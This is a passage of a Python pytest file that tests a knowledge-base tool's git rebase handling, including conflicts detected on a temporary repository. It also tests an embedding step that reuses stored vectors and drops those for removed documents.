    assert _git(repo, "merge-base", "HEAD", main_now) == main_now
    landed = [json.loads(x) for x in (repo / OWN).read_text().splitlines()]
    assert docs_after(tmp_path, {WATCH: _state(build="2.0")}, landed)[WATCH] == _state(build="2.0", o0="a2")
    assert (repo / "data/route-reference.json").read_text() == '{"steps": 1}\n'
    # Main moved the same value differently: a conflict, the branch as it was.
    before = _git(repo, "rev-parse", "HEAD")
    kbs({}, {base: {WATCH: _state()}, main_now: {WATCH: _state(o0="a3")}})
    assert land.rebase(base)["state"] == "conflict"
    assert _git(repo, "rev-parse", "HEAD") == before


def test_lands_rebase_still_stops_on_a_conflict_in_any_other_file(repo, monkeypatch):
    base = _git(repo, "rev-parse", "HEAD")
    _git(repo, "switch", "-q", "-c", "kb-official")
    (repo / "data/route-reference.json").write_text('{"steps": 1}\n')
    _git(repo, "commit", "-qam", "official")
    _git(repo, "switch", "-q", "main")
    (repo / "data/route-reference.json").write_text('{"steps": 2}\n')
    _git(repo, "commit", "-qam", "main")
    main_now = _git(repo, "rev-parse", "HEAD")
    _git(repo, "switch", "-q", "kb-official")
    _git(repo, "update-ref", "refs/remotes/origin/main", main_now)
    monkeypatch.setattr(land, "ROOT", repo)
    real = land.git
    monkeypatch.setattr(land, "git", lambda *a, **k: "" if a[:1] == ("fetch",) else real(*a, **k))
    assert land.rebase(base)["state"] == "conflict"
    assert (repo / "data/route-reference.json").read_text() == '{"steps": 1}\n'


def test_embed_keeps_the_vectors_it_has_and_embeds_nothing_known(tmp_path, monkeypatch):
    np = pytest.importorskip("numpy")
    emb = load("embed")
    v = {k: np.full(emb.embed.DIMS, i, dtype=np.float32) for i, k in enumerate(("a", "b", "c"))}
    with kbtest.use(tmp_path, {}):
        api.put_vectors(v)
        monkeypatch.setattr(emb, "documents", lambda: {"a": "A", "b": "B"})
        monkeypatch.setattr(emb.embed, "Encoder", lambda d: pytest.fail("a known text was embedded again"))
        assert emb.main([]) == 0
        assert sorted(api.vector_keys()) == ["a", "b"]  # c's text is gone: its vector too
